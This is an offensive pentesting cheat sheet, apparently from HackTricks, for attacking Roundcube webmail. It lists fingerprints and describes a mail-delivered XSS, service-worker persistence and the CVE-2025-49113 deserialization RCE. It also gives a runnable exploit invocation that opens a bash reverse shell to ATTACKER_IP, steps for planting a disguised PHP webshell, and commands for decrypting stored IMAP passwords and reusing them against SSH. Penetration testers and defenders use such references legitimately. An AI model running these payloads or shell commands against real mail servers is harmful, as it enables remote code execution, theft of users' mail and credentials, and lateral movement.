# Roundcube Webmail

`network-services-pentesting/pentesting-web/roundcube.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/roundcube.md)

> Roundcube PHP webmail attack surface: mail-delivered XSS in the authenticated origin (desanitization/service-worker persistence), authenticated PHP object-deserialization RCE (CVE-2025-49113), and post-exploitation IMAP-password recovery from encrypted session blobs.

## Fire when you see (fingerprints)
- HTML source leaks rcversion (e.g. rcmail.env.rcversion) / string 'roundcube'
- Default container/VM path /var/www/html/roundcube ; main config config/config.inc.php
- Hosted on mail.* HTTPS vhost; query routing like ?_task=mail&_action=get&_mbox=&_uid=&_part=
- Backing IMAP service (enumerate separately)
- Plugins dir (newmail_notifier, markasjunk, managesieve, modoboa); public_html/ entry point on 1.7


## Detection
- curl -sk https://mail.example.tld/ | grep -Eio 'roundcube|rcversion[^,;<]+'
- Identify exact package build + enabled plugins (distro backports patches, so version string alone is insufficient)
- rg -n 'plugins|virtuser_query|markasjunk|managesieve|modoboa|session' config/ plugins/ (after FS access)
- For XSS: send corpus of HTML/SVG/CSS/text-enriched/TNEF(winmail.dat)/unusual MIME, compare raw MIME to final DOM for attributes/URLs created AFTER sanitizer
- Inspect browser DevTools Application -> Service Workers & Storage for unexpected worker controlling the Roundcube origin
- CVE-2025-49113 blind timing: time php CVE-2025-49113.php URL user pass 'sleep 5'


## Exploitation
- Mail-XSS desanitization (<=1.5.7 / <=1.6.7): message_body() sanitizes then html4inline() re-parses legacy <body> attrs with regex; unbalanced quote creates event handler (onanimationstart using Roundcube's own CSS animation) -> JS on mere message view
- Unsafe attachment path: CSS filtering weakness discloses message/attachment id + large overlay link; JS attachment served same-origin from root query-string route -> register as service worker with broad scope -> persistently rewrite later responses across reloads/restarts
- CVE-2025-49113 (auth RCE): unvalidated _from parameter in program/actions/settings/upload.php injects attacker data later unserialized -> gadget chain -> RCE in web context (<1.5.10, 1.6.x<1.6.11)
- Modern surfaces: virtuser_query processes login-controlled values pre-auth; Redis/memcache session handling exposes file-op primitives; LDAP autovalues & markasjunk cmd_learn bridge user data to eval/shell; IMAP LITERAL+ byte-count desync; ManageSieve rule names reach generated Sieve source


## Escalation
- XSS in authenticated origin -> read mail/contacts, send mail, steal CSRF tokens, observe entered credentials
- 2026 chain: desanitization XSS -> in-browser stealer escapes message frame via DOM traversal -> collects creds/cookies/2FA -> reuses session+CSRF token to fire CVE-2025-49113 deserialization RCE
- Persistence via PHP webshell planted at plugins/newmail_notifier/mail_preview.php (timestamps copied from legit plugin)
- Post-exploit: decrypt IMAP passwords from session table using des_key/cipher config; older session rows hold prior users' passwords -> lateral movement into other mailboxes; try reuse against SSH


## Bypasses
- Sanitizing original HTML insufficient if a later transformation (html4inline regex parse) re-weaponizes it (post-sanitization desanitization)
- CSS proxy / remote-content allowlist bypassed with alternative host reps: DNS aliases, trailing-dot names, IPv6-mapped IPv4, CGNAT 100.64.0.0/10, link-local IPv6 fe80::/10 (normalize/resolve before allow/deny)


## Payloads
```
git clone https://github.com/hakaioffsec/CVE-2025-49113-exploit.git ; php CVE-2025-49113.php http://mail.target.tld USER PASS CMD
php CVE-2025-49113.php http://mail.target.tld user 'pass' "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'"
Authenticated attachment probe: curl -sk -b roundcube.cookies '.../?_task=mail&_action=get&_mbox=INBOX&_uid=UID&_part=PART'
./bin/decrypt.sh CIPHERTEXT_BASE64  (Roundcube decrypt helper using des_key)
printf '%s' 'BASE64_SESSION_VARS' | base64 -d | tr ';' '\n' | grep -i password
```


## Tools
- hakaioffsec/CVE-2025-49113-exploit (PoC)
- Roundcube bin/decrypt.sh
- mysql client
- curl, rg, python (3DES/AES session decrypt)


## Notes
- Session password cipher: default DES-EDE3-CBC but cipher_method configurable (e.g. AES-256-CBC); ciphertext format Base64(IV(8B)||CT), 3DES-CBC 24B key PKCS#7
- Config holds db_dsnw and des_key (24-byte); session table vars may be base64 PHP state
- As of Sep 2026 fixes at 1.6.19 and 1.7.4; upgrade past minimum fix
- Floor: limit rows, do not record full session values or live third-party credentials; capture one redacted record


## Related
- ../pentesting-imap.md (backing IMAP service)
- PHP object deserialization / gadget chains
